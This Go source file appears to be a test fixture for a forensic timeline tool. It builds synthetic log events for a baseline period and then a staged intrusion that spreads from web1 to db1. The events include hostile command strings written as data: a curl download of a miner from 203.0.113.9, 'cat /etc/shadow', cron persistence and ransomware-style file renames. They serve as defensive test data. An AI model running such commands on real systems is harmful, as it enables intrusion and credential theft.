// Package fixture builds a small, fixed case for tests: three days on two
// hosts, then an attack that spreads from one to the other.
package fixture

import (
	"fmt"
	"time"

	"github.com/Vasant18/inquest/event"
)

// Start is the first moment of the case.
var Start = time.Date(2026, 3, 1, 0, 0, 0, 0, time.UTC)

// Hosts is the inventory.
var Hosts = map[string][]string{"web1": {"10.0.0.11"}, "db1": {"10.0.0.12"}, "app1": {"10.0.0.13"}}

type kv = map[string]string

// Builder collects events.
type Builder struct{ Events []event.Event }

func H(n int) time.Duration { return time.Duration(n) * time.Hour }
func M(n int) time.Duration { return time.Duration(n) * time.Minute }
func S(n int) time.Duration { return time.Duration(n) * time.Second }

// Add appends an event at an offset from Start and returns its ID.
func (b *Builder) Add(at time.Duration, kind event.Kind, e event.Event) string {
	e.ID = fmt.Sprintf("e%05d", len(b.Events))
	e.Time, e.Kind = Start.Add(at), kind
	if e.Host == "" {
		e.Host = "web1"
	}
	e.Source = "fixture"
	e.Raw = event.Raw{Source: "fixture", Line: len(b.Events) + 1, Text: fmt.Sprintf("raw line %d of %s", len(b.Events)+1, kind)}
	b.Events = append(b.Events, e)
	return e.ID
}

// Padded returns the events with two markers that make the case three days
// long, sorted by time.
func (b *Builder) Padded() []event.Event {
	evs := append([]event.Event(nil), b.Events...)
	for i, at := range []time.Duration{0, H(72)} {
		evs = append(evs, event.Event{ID: fmt.Sprintf("pad%d", i), Time: Start.Add(at), Kind: event.BackupSnapshot, Host: "pad", Source: "fixture",
			Raw: event.Raw{Source: "fixture", Line: 9000 + i, Text: "pad"}, Attrs: kv{"verdict": "clean", "id": fmt.Sprintf("pad%d", i)}})
	}
	event.Sort(evs)
	return evs
}

// Baseline adds a quiet three days: logins, sudo, and clean backups.
func (b *Builder) Baseline() {
	for d := 0; d < 3; d++ {
		b.Add(H(24*d+9), event.AuthOK, event.Event{User: "admin", SrcIP: "192.0.2.1", PID: 100 + d, Attrs: kv{"service": "sshd"}})
		b.Add(H(24*d+9)+M(1), event.Sudo, event.Event{AUID: "admin", User: "root", Cmd: "apt update", Outcome: "success"})
	}
	b.Add(H(1), event.AuthOK, event.Event{User: "admin", SrcIP: "192.0.2.1", PID: 90})
	b.Add(H(3), event.AuthOK, event.Event{User: "admin", SrcIP: "192.0.2.1", PID: 92})
	b.Add(H(2), event.SessionOpen, event.Event{User: "deploy", UID: "1001", PID: 91, Attrs: kv{"service": "sshd"}})
	for i := 0; i <= 12; i++ {
		b.Add(H(6*i), event.BackupSnapshot, event.Event{Attrs: kv{"id": fmt.Sprintf("web-%02d", 6*i), "verdict": "clean", "asset": "/srv"}})
		b.Add(H(6*i)+M(30), event.BackupSnapshot, event.Event{Host: "db1", Attrs: kv{"id": fmt.Sprintf("db-%02d", 6*i), "verdict": "clean", "asset": "/var/lib/db"}})
	}
}

// Intrusion adds an attack on web1 that spreads to db1: a password guessed, a
// dropper, persistence, stolen password hashes, a beacon, a hop to db1, and
// ransomware there. Two indicators are listed for it.
func (b *Builder) Intrusion() {
	b.Add(H(1), event.IOC, event.Event{Host: "-", Attrs: kv{"ioc_type": "ip", "ioc_value": "203.0.113.9", "label": "miner pool"}})
	b.Events[len(b.Events)-1].Time = time.Unix(0, 0).UTC()
	for i := 0; i < 12; i++ {
		b.Add(H(30)+time.Duration(i)*S(10), event.AuthFail, event.Event{User: []string{"root", "admin", "deploy"}[i%3], SrcIP: "198.51.100.7", Attrs: kv{"service": "sshd"}})
	}
	b.Add(H(30)+M(4), event.AuthOK, event.Event{User: "deploy", SrcIP: "198.51.100.7", PID: 1240, Attrs: kv{"service": "sshd"}})
	b.Add(H(30)+M(4)+S(1), event.SessionOpen, event.Event{User: "deploy", SrcIP: "198.51.100.7", PID: 1240, AUID: "1001", Attrs: kv{"ses": "7", "service": "sshd"}})
	ses := kv{"ses": "7", "euid": "1001"}
	b.Add(H(30)+M(5), event.Exec, event.Event{PID: 1300, PPID: 1240, UID: "1001", AUID: "1001", Exe: "/bin/bash", Cmd: "-bash", Attrs: ses})
	b.Add(H(30)+M(6), event.Exec, event.Event{PID: 1301, PPID: 1300, UID: "1001", AUID: "1001", Exe: "/usr/bin/curl", Cmd: "curl -o /tmp/.x/miner http://203.0.113.9/a", Attrs: ses})
	b.Add(H(30)+M(6)+S(1), event.FileCreate, event.Event{PID: 1301, UID: "1001", AUID: "1001", Exe: "/usr/bin/curl", Path: "/tmp/.x/miner", Attrs: ses})
	b.Add(H(30)+M(7), event.FileChmod, event.Event{PID: 1302, Path: "/tmp/.x/miner", Attrs: kv{"mode": "0755", "ses": "7"}})
	b.Add(H(30)+M(8), event.Exec, event.Event{PID: 1303, PPID: 1300, UID: "1001", AUID: "1001", Exe: "/tmp/.x/miner", Cmd: "/tmp/.x/miner", Attrs: ses})
	for i := 0; i < 12; i++ {
		b.Add(H(30)+M(10)+time.Duration(i)*time.Minute, event.NetConn, event.Event{PID: 1303, DstIP: "203.0.113.9", DstPort: 443, UID: "1001", AUID: "1001", Attrs: ses})
	}
	b.Add(H(30)+M(25), event.Sudo, event.Event{AUID: "1001", UID: "1001", Cmd: "/bin/bash", Attrs: kv{"ses": "7"}, Outcome: "success"})
	b.Add(H(30)+M(26), event.Exec, event.Event{PID: 1400, PPID: 1300, UID: "0", AUID: "1001", Exe: "/bin/bash", Cmd: "bash", Attrs: kv{"ses": "7", "euid": "0"}})
	b.Add(H(30)+M(27), event.FileRead, event.Event{PID: 1401, PPID: 1400, UID: "0", AUID: "1001", Exe: "/bin/cat", Path: "/etc/shadow", Attrs: kv{"ses": "7", "euid": "0"}})
	b.Add(H(30)+M(27), event.Exec, event.Event{PID: 1401, PPID: 1400, UID: "0", AUID: "1001", Exe: "/bin/cat", Cmd: "cat /etc/shadow", Attrs: kv{"ses": "7", "euid": "0"}})
	b.Add(H(30)+M(28), event.FileWrite, event.Event{PID: 1402, PPID: 1400, UID: "0", AUID: "1001", Exe: "/bin/sh", Path: "/etc/cron.d/miner", Attrs: kv{"ses": "7", "euid": "0"}})
	b.Add(H(31), event.NetConn, event.Event{SrcIP: "10.0.0.11", DstIP: "10.0.0.12", DstPort: 22, Attrs: kv{"direction": "out"}})
	b.Add(H(31)+S(1), event.AuthOK, event.Event{Host: "db1", User: "deploy", SrcIP: "10.0.0.11", PID: 77, Attrs: kv{"service": "sshd"}})
	b.Add(H(31)+S(2), event.SessionOpen, event.Event{Host: "db1", User: "deploy", SrcIP: "10.0.0.11", PID: 77, AUID: "1001", Attrs: kv{"ses": "3", "service": "sshd"}})
	b.Add(H(31)+M(1), event.Exec, event.Event{Host: "db1", PID: 9000, PPID: 77, UID: "1001", AUID: "1001", Exe: "/tmp/enc", Cmd: "/tmp/enc /srv/data", Attrs: kv{"ses": "3", "euid": "1001"}})
	for i := 0; i < 60; i++ {
		b.Add(H(31)+M(2)+time.Duration(i)*S(1), event.FileRename, event.Event{Host: "db1", PID: 9000, UID: "1001", AUID: "1001", Exe: "/tmp/enc",
			Path: fmt.Sprintf("/srv/data/f%03d.db", i), NewPath: fmt.Sprintf("/srv/data/f%03d.db.locked", i), Attrs: kv{"ses": "3"}})
	}
	b.Add(H(31)+M(4), event.FileCreate, event.Event{Host: "db1", PID: 9000, UID: "1001", Exe: "/tmp/enc", Path: "/srv/data/HOW_TO_DECRYPT.txt", Attrs: kv{"ses": "3"}})
	b.Add(H(30)+M(30), event.BackupSnapshot, event.Event{Attrs: kv{"id": "web-late", "verdict": "clean", "asset": "/srv"}})
	b.Add(H(36), event.BackupSnapshot, event.Event{Attrs: kv{"id": "web-bad", "verdict": "suspect", "asset": "/srv"}})
	b.Add(H(40), event.BackupSnapshot, event.Event{Host: "db1", Attrs: kv{"id": "db-infected", "verdict": "infected", "asset": "/var/lib/db"}})
}

// Case returns the baseline and the intrusion together.
func Case() ([]event.Event, map[string][]string) {
	b := &Builder{}
	b.Baseline()
	b.Intrusion()
	return b.Padded(), Hosts
}
